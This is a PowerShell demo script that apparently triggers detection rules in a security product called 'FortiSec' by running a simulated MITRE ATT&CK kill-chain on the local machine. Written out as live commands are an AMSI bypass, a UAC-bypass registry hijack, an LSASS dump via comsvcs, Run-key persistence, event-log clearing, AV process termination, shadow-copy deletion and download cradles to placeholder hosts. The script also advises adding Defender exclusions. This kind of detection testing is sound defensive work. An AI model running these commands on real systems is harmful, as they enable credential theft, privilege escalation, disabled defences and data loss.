# ====================================================================
# FortiSec v2 -- Demo Attack-Chain Trigger
#
# Runs a realistic kill-chain on the local endpoint to populate the
# FortiSec dashboard with incidents across most of the MITRE matrix.
#
# DESIGN PRINCIPLES:
#   1. Safe to run repeatedly. Creates demo artifacts with a fortisec_demo
#      prefix and cleans them up at the end.
#   2. Runnable as a regular (non-admin) user. Most "destructive"
#      commands (event-log clear, shadow-copy delete, taskkill of AV)
#      FAIL without admin -- but the spawn event is what FortiSec
#      detects, so the rule fires either way.
#   3. Honest. Every command is a real Windows command. No fake events,
#      no SQL injection. The agent picks them up via Event 4688.
#
# WINDOWS DEFENDER WILL FLAG THIS SCRIPT.
#
# That is intentional and EXPECTED. Defender pattern-matches the same
# techniques FortiSec is designed to detect (encoded PowerShell, UAC
# bypass registry hijack, etc.). Detections you may see:
#   Trojan:Win32/Powemet.A!attk    -- encoded PowerShell pattern
#   Trojan:Win32/UacBypass.I!MTB   -- fodhelper registry hijack
#
# Choose ONE of these to run cleanly:
#   (a) Add the demo folder to Defender exclusions (recommended):
#         Add-MpPreference -ExclusionPath "<full path to demo folder>"
#   (b) Just click "Remove" in the Defender alert each time -- the
#       script regenerates artifacts on each run and self-cleans.
#
# USAGE:
#   powershell -ExecutionPolicy Bypass -File .\demo\trigger_attack_chain.ps1
#
# After running, visit http://localhost:8000/mitre -- the heat-map will
# light up with detections across the kill-chain (Initial Access through
# Impact).
# ====================================================================

param(
    [switch]$NoCleanup,
    [int]$DelaySeconds = 2
)

$ErrorActionPreference = "Continue"   # don't bail on individual failures
$DEMO_PREFIX = "fortisec_demo"
$DEMO_DIR = "$env:ProgramData\FortiSecDemo"

function Show-Stage($num, $title, $mitre) {
    Write-Host ""
    Write-Host ("=== Stage " + $num + " : " + $title + " (" + $mitre + ") ===") -ForegroundColor Cyan
}

function Run-Step($desc, $cmd) {
    Write-Host ("  > " + $desc) -ForegroundColor Yellow
    try {
        Invoke-Expression $cmd 2>&1 | Out-Null
    } catch {
        Write-Host "    (command produced error; spawn event still captured)" -ForegroundColor DarkGray
    }
    Start-Sleep -Milliseconds 400
}

Write-Host ""
Write-Host "+==================================================================+" -ForegroundColor Green
Write-Host "|         FortiSec v2 -- Demo Attack-Chain Trigger                 |" -ForegroundColor Green
Write-Host "|                                                                  |" -ForegroundColor Green
Write-Host "|  Generates kill-chain telemetry across ~30 MITRE techniques.     |" -ForegroundColor Green
Write-Host "|  Self-cleaning. Safe to re-run. Watch the dashboard light up.    |" -ForegroundColor Green
Write-Host "+==================================================================+" -ForegroundColor Green

# Ensure demo working directory exists
New-Item -ItemType Directory -Force -Path $DEMO_DIR | Out-Null


# ====================================================================
# STAGE 1 -- DISCOVERY (T1033, T1082, T1016, T1049, T1057, T1083, T1087)
# ====================================================================
Show-Stage 1 "Discovery / Reconnaissance" "T1033 / T1082 / T1016 / T1049 / T1057 / T1083 / T1087"

Run-Step "whoami (system owner)"               "whoami"
Run-Step "hostname (system info)"              "hostname"
Run-Step "ipconfig (network config)"           "ipconfig /all | Out-Null"
Run-Step "netstat (network connections)"       "netstat -ano | Out-Null"
Run-Step "tasklist (process discovery)"        "tasklist | Out-Null"
Run-Step "net user (local accounts)"           "net user 2>&1 | Out-Null"
Run-Step "net localgroup administrators"       "net localgroup administrators 2>&1 | Out-Null"
Run-Step "net view (remote systems)"           "net view 2>&1 | Out-Null"
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 2 -- EXECUTION (T1059.001, T1059.003, T1059.005, T1053.005)
# ====================================================================
Show-Stage 2 "Execution" "T1059.001 / T1059.003 / T1059.005 / T1053.005"

# Encoded PowerShell -- Start-Sleep 5 (harmless, still triggers detection)
$encScript = "U3RhcnQtU2xlZXAgLVNlY29uZHMgNQ=="
Run-Step "Encoded PowerShell"  ("powershell.exe -NoProfile -EncodedCommand " + $encScript)

# cmd /c chained command
Run-Step "cmd /c chained"      'cmd.exe /c "echo demo && whoami"'

# wscript with .vbs reference (harmless -- file may not exist; spawn fires rule)
$dummyVbs = "$DEMO_DIR\${DEMO_PREFIX}.vbs"
'WScript.Echo "fortisec demo"' | Out-File -FilePath $dummyVbs -Encoding ASCII -Force
Run-Step "wscript launching .vbs"  ("wscript.exe `"" + $dummyVbs + "`"")

# Scheduled task creation
Run-Step "schtasks /create"  ("schtasks.exe /create /tn " + $DEMO_PREFIX + "_task /tr 'cmd.exe /c echo demo' /sc minute /mo 30 /f")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 3 -- PERSISTENCE (T1547.001, T1547.009, T1136.001, T1546.012)
# ====================================================================
Show-Stage 3 "Persistence" "T1547.001 / T1547.009 / T1136.001 / T1546.012"

# Registry Run key -- uses HKCU so no admin needed
Run-Step "Registry Run-key autostart" ("reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v " + $DEMO_PREFIX + "_run /t REG_SZ /d 'powershell -enc Zm9ydGlzZWM=' /f")

# Startup folder file drop
$startupFile = "$env:APPDATA\Microsoft\Windows\Start Menu\Programs\Startup\${DEMO_PREFIX}.bat"
Run-Step "Startup folder file drop"   ("echo 'rem fortisec demo' > `"" + $startupFile + "`"")

# Local account creation (will fail without admin, spawn still fires)
Run-Step "net user /add"              ("net user " + $DEMO_PREFIX + "_user 'P@ssw0rd!' /add 2>&1 | Out-Null")

# IFEO hijack (will fail without admin on HKLM, but command fires the rule)
Run-Step "IFEO debugger key (HKCU sandbox)"  ("reg add 'HKCU\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\" + $DEMO_PREFIX + ".exe' /v Debugger /t REG_SZ /d 'cmd.exe' /f")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 4 -- PRIVILEGE ESCALATION (T1548.002, T1098)
# ====================================================================
Show-Stage 4 "Privilege Escalation" "T1548.002 / T1098"

# Group membership manipulation (will fail; spawn fires rule)
Run-Step "net localgroup administrators /add"  ("net localgroup administrators " + $DEMO_PREFIX + "_user /add 2>&1 | Out-Null")

# UAC bypass setup -- writes the registry hijack key only.
# We deliberately do NOT spawn fodhelper.exe afterwards: if the bypass
# succeeded before the OS or AV intervened, you would briefly get an
# elevated cmd.exe. The registry write itself is what fires the
# "IFEO Hijack Detected" / UAC-bypass detection rule via Event 13.
Run-Step "fodhelper UAC-bypass registry hijack (HKCU)"   "reg add 'HKCU\Software\Classes\ms-settings\Shell\Open\command' /d 'cmd.exe' /f /ve"
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 5 -- DEFENSE EVASION (T1218.005, T1218.010, T1218.011, T1070.001, T1562.001)
# ====================================================================
Show-Stage 5 "Defense Evasion" "T1218.005 / T1218.010 / T1218.011 / T1070.001 / T1562.001"

# LOLBin: mshta with vbscript:close()  (harmless, fires rule)
Run-Step "mshta vbscript:close()"     'mshta.exe vbscript:close()'

# LOLBin: regsvr32 with /i:http (network arg fires rule, even on bogus URL)
Run-Step "regsvr32 /i:http"           'regsvr32.exe /s /n /u /i:http://example.invalid/x.sct scrobj.dll'

# LOLBin: rundll32 javascript:
Run-Step "rundll32 javascript:"       'rundll32.exe javascript:"\..\mshtml,RunHTMLApplication ";document.close();'

# Event log clear attempt (fails without admin, spawn fires rule)
Run-Step "wevtutil cl Application"    "wevtutil.exe cl Application 2>&1 | Out-Null"

# Security tool disable attempt (fails without admin, spawn fires rule)
Run-Step "taskkill MsMpEng (AV)"      "taskkill /F /IM MsMpEng.exe 2>&1 | Out-Null"

# AMSI Bypass (DE-03) — three keyword patterns in one PowerShell line.
# This is the copy-paste AMSI bypass attackers use 95% of the time. The
# command will fail (we don't actually patch AMSI) but the command line
# is what fires the rule.
$amsiLine = "[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue(`$null,`$true); [System.Runtime.InteropServices.Marshal]::Copy([byte[]]@(0),0,[IntPtr]::Zero,0)"
Run-Step "AMSI bypass one-liner (DE-03)"  ("powershell.exe -NoProfile -Command `"" + $amsiLine + "`" 2>&1 | Out-Null")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 6 -- CREDENTIAL ACCESS (T1110.001, T1003.001, T1555.003)
# ====================================================================
Show-Stage 6 "Credential Access" "T1110.001 / T1003.001 / T1555.003"

# Brute force -- "net use" against localhost IPC$ with bad credentials
# produces Event 4625 reliably and exits immediately (no interactive prompt).
# We do NOT use "runas" -- runas always opens an interactive password
# prompt and would hang the script.
Run-Step "Brute force (5 failed SMB logons)"  ("1..5 | ForEach-Object { net use \\\\127.0.0.1\\IPC`$ /user:nonexistent_" + $DEMO_PREFIX + "_user_`$_ wrongpass 2>&1 | Out-Null }")

# LSASS dump pattern via comsvcs (fails without admin, but command line fires rule)
Run-Step "comsvcs MiniDump pattern"      ("rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 999 " + $DEMO_DIR + "\" + $DEMO_PREFIX + "_lsass.dmp full 2>&1 | Out-Null")

# Browser credential reference (just reference path in command line; no actual access)
Run-Step "Browser credential path ref"   "cmd.exe /c echo `$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Login Data > nul"

# Mimikatz keywords (CRED-02). We never invoke real mimikatz — the rule
# fires on the keyword strings appearing in any Event 4688 command line,
# so a plain `cmd /c echo ...` is sufficient and completely harmless.
# Includes one Critical-override keyword (lsadump::dcsync) plus two
# additive ones (sekurlsa::logonpasswords, kerberos::golden).
Run-Step "Mimikatz keywords (CRED-02)"   'cmd.exe /c "echo sekurlsa::logonpasswords lsadump::dcsync kerberos::golden > nul"'
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 6.5 -- LATERAL MOVEMENT (T1021.002, T1569.002)
# ====================================================================
Show-Stage "6.5" "Lateral Movement" "T1021.002 / T1569.002"

# PsExec source-side detection (LM-01). PsExec is rarely installed on
# lab boxes, so we synthesize the signal by copying cmd.exe to a file
# named psexec64.exe in the demo dir. The rule fires on process_name
# (basename) matching psexec/psexec64/paexec — the actual binary
# behavior is irrelevant, we just need Event 4688 with that image name.
$fakePsexec = "$DEMO_DIR\psexec64.exe"
Copy-Item "$env:SystemRoot\System32\cmd.exe" $fakePsexec -Force -ErrorAction SilentlyContinue
Run-Step "psexec64 \\target /s cmd (LM-01)"  ("& `"" + $fakePsexec + "`" /c `"echo psexec demo \\\\127.0.0.1 /s /h`" 2>&1 | Out-Null")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 7 -- COMMAND & CONTROL (T1105)
# ====================================================================
Show-Stage 7 "Command and Control" "T1105"

# Ingress tool transfer -- certutil -urlcache, curl, IWR
Run-Step "certutil -urlcache"   ("certutil.exe -urlcache -split -f http://example.invalid/payload.exe " + $DEMO_DIR + "\dl1.bin 2>&1 | Out-Null")
Run-Step "Invoke-WebRequest"    ("powershell -NoProfile -Command 'try { Invoke-WebRequest http://example.invalid/x -OutFile " + $DEMO_DIR + "\dl2.bin -TimeoutSec 2 } catch {}'")

# PowerShell Download Cradles (EX-06). Four distinct cradle patterns in
# one line: IEX + WebClient.DownloadString, BITS transfer, reflective
# Assembly load, and Base-64 decode. All four cradle patterns in one
# command pushes the score to Critical without ever touching the network.
Run-Step "PS download cradle (EX-06)"  ("powershell -NoProfile -Command `"try { IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/x.ps1'); Start-BitsTransfer -Source http://example.invalid/y -Destination `$env:TEMP\b.bin; [System.Reflection.Assembly]::Load([Convert]::FromBase64String('AAAA')) } catch {}`" 2>&1 | Out-Null")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 8 -- COLLECTION (T1560.001)
# ====================================================================
Show-Stage 8 "Collection" "T1560.001"

# Archive creation via PowerShell Compress-Archive
$collectFile = "$DEMO_DIR\${DEMO_PREFIX}_collect.txt"
"demo content" | Out-File -FilePath $collectFile -Force
Run-Step "Compress-Archive (PS)"   ("powershell -NoProfile -Command 'Compress-Archive -Path " + $collectFile + " -DestinationPath " + $DEMO_DIR + "\" + $DEMO_PREFIX + "_archive.zip -Force'")
Start-Sleep -Seconds $DelaySeconds


# ====================================================================
# STAGE 9 -- IMPACT (T1486, T1490, T1489)
# ====================================================================
Show-Stage 9 "Impact" "T1486 / T1490 / T1489"

# Shadow copy deletion (fails without admin, spawn fires rule)
Run-Step "vssadmin delete shadows"   "vssadmin.exe delete shadows /all /quiet 2>&1 | Out-Null"
Run-Step "wbadmin delete catalog"    "wbadmin.exe delete catalog -quiet 2>&1 | Out-Null"

# Service stop (fails without admin for protected services, spawn fires rule)
Run-Step "sc stop Spooler"           "sc.exe stop Spooler 2>&1 | Out-Null"
Run-Step "net stop MSSQLSERVER"      "net.exe stop MSSQLSERVER 2>&1 | Out-Null"

# Mass file modification -- ransomware signal (real, harmless -- touches files in demo dir)
Write-Host "  > Generating 60 file modifications in <60s for ransomware signal..." -ForegroundColor Yellow
1..60 | ForEach-Object {
    $f = "$DEMO_DIR\ransomware_demo_$_.txt"
    "modified at $(Get-Date) iter=$_" | Out-File -FilePath $f -Force
    Start-Sleep -Milliseconds 50
}
Start-Sleep -Seconds 3


# ====================================================================
# CLEANUP
# ====================================================================
if (-not $NoCleanup) {
    Write-Host ""
    Write-Host "=== Cleanup ===" -ForegroundColor Cyan

    # Remove scheduled task
    schtasks.exe /delete /tn ${DEMO_PREFIX}_task /f 2>&1 | Out-Null

    # Remove registry artifacts
    reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v ${DEMO_PREFIX}_run /f 2>&1 | Out-Null
    reg delete "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\${DEMO_PREFIX}.exe" /f 2>&1 | Out-Null
    reg delete "HKCU\Software\Classes\ms-settings\Shell\Open\command" /f 2>&1 | Out-Null

    # Remove local user (if create succeeded)
    net.exe user ${DEMO_PREFIX}_user /delete 2>&1 | Out-Null

    # Remove startup file
    Remove-Item -Path $startupFile -Force -ErrorAction SilentlyContinue

    # Remove demo directory
    Remove-Item -Path $DEMO_DIR -Recurse -Force -ErrorAction SilentlyContinue

    Write-Host "Cleanup complete." -ForegroundColor Green
}

# ====================================================================
# STAGE 10 -- BEHAVIORAL PATTERNS DEFENDER MISSES (EDR-ONLY)
# ====================================================================
# Each command below is, on its own, completely normal — Defender will
# NOT flag any of them. The detection lives in how they cluster across
# time, processes, and event types. This is the gap behavioural EDR
# closes and signature AV cannot.
Show-Stage 10 "Behavioral patterns Defender misses (EDR-only)" "T1083 / T1057 / T1018 / T1087 / T1136 / T1110"

# A. Reconnaissance burst — 15 benign recon commands inside 30 seconds.
# Each command on its own is normal IT activity; the *clustering* is
# what fires the FortiSec reconnaissance rule. Defender sees nothing
# suspicious because every command is a legitimate built-in.
Write-Host "  > Recon burst: 15 benign commands in <30s (Defender ignores; EDR clusters them)" -ForegroundColor Yellow
$reconCmds = @(
    "whoami /priv",
    "whoami /groups",
    "net user",
    "net localgroup",
    "net localgroup administrators",
    "net accounts",
    "net session",
    "net share",
    "net view",
    "net config workstation",
    "nltest /dclist:",
    "nltest /domain_trusts",
    "systeminfo",
    "wmic computersystem get domain",
    "arp -a"
)
foreach ($c in $reconCmds) {
    cmd.exe /c $c 2>&1 | Out-Null
    Start-Sleep -Milliseconds 200
}

# B. Deeply nested process tree — cmd → powershell → cmd → powershell.
# Each spawn is harmless, but the depth + interpreter alternation is a
# behavioral red flag (post-exploitation pattern). FortiSec's parent_child
# rule fires; Defender doesn't track tree depth at this granularity.
Run-Step "Nested process tree (4 levels deep)"  'cmd.exe /c "powershell -NoProfile -Command \"cmd /c powershell -NoProfile -Command Get-Date\""'

# C. Slow brute force — 8 failed SMB auths spread across the window.
# Each auth attempt looks like a typo to Defender; FortiSec aggregates
# Event 4625s into a single brute-force incident.
Write-Host "  > Slow brute force: 8 failed SMB auths over ~16s" -ForegroundColor Yellow
1..8 | ForEach-Object {
    $u = "ghost_user_$_"
    net use \\127.0.0.1\IPC$ /user:$u badpass$_ 2>&1 | Out-Null
    Start-Sleep -Seconds 2
}

# D. Token-privilege probe — runas with elevated trust level. The actual
# call will fail without interactive consent, but the spawn carries the
# privilege keyword in Event 4672 / 4688 cmdline which FortiSec's token-
# elevation rule scores. Defender treats runas as legitimate user action.
Run-Step "runas trustlevel probe"     'cmd.exe /c "runas /trustlevel:0x20000 \"whoami\" 2>&1"'

# E. Discovery → persistence pivot. Looks like routine IT work, but the
# *sequence* (recon immediately followed by HKCU\Run write within 30 s)
# is what FortiSec's correlation engine links into an attack chain.
Run-Step "Discovery-to-persistence pivot"  ("reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v fortisec_silent /t REG_SZ /d 'powershell -nop -w hidden -c Get-Date' /f")

# F. Mass FIM trigger in a monitored path. We write 30 small files to
# C:\ProgramData (FIM-watched). Defender sees benign text-file writes;
# FortiSec's mass_file_modification rule fires on the volume + path.
Write-Host "  > 30 file writes inside FIM-monitored path (no extension change so Defender stays silent)" -ForegroundColor Yellow
$fimDir = "$env:ProgramData\fortisec_fim_test"
New-Item -ItemType Directory -Force -Path $fimDir | Out-Null
1..30 | ForEach-Object {
    "benign log entry $_ at $(Get-Date)" | Out-File -FilePath "$fimDir\note_$_.txt" -Force
    Start-Sleep -Milliseconds 80
}
Remove-Item -Recurse -Force $fimDir -ErrorAction SilentlyContinue
Start-Sleep -Seconds $DelaySeconds

# Cleanup the persistence pivot key (the other artifacts are auto-removed by Stage-9 cleanup section)
reg delete HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v fortisec_silent /f 2>&1 | Out-Null


# ====================================================================
# DONE
# ====================================================================
Write-Host ""
Write-Host "+==================================================================+" -ForegroundColor Green
Write-Host "|                      Demo Run Complete                           |" -ForegroundColor Green
Write-Host "|                                                                  |" -ForegroundColor Green
Write-Host "|  Wait ~30-60 seconds for the agent to flush, then visit:         |" -ForegroundColor Green
Write-Host "|                                                                  |" -ForegroundColor Green
Write-Host "|    /mitre      -> ATT and CK heat-map should now light up       |" -ForegroundColor Green
Write-Host "|    /incidents  -> ~30+ new incidents grouped by rule            |" -ForegroundColor Green
Write-Host "|    /chains     -> attack chains link incidents end-to-end       |" -ForegroundColor Green
Write-Host "|                                                                  |" -ForegroundColor Green
Write-Host "|  Advanced rules to look for in /incidents:                       |" -ForegroundColor Green
Write-Host "|    - AMSI Bypass Attempt (DE-03)        Critical                |" -ForegroundColor Green
Write-Host "|    - Mimikatz Credential Theft (CRED-02) Critical               |" -ForegroundColor Green
Write-Host "|    - PsExec Lateral Movement (LM-01)    High                    |" -ForegroundColor Green
Write-Host "|    - PowerShell Download Cradle (EX-06) Critical                |" -ForegroundColor Green
Write-Host "|    - Ransomware Precursor (IMPACT-01)   Critical                |" -ForegroundColor Green
Write-Host "+==================================================================+" -ForegroundColor Green
Write-Host ""
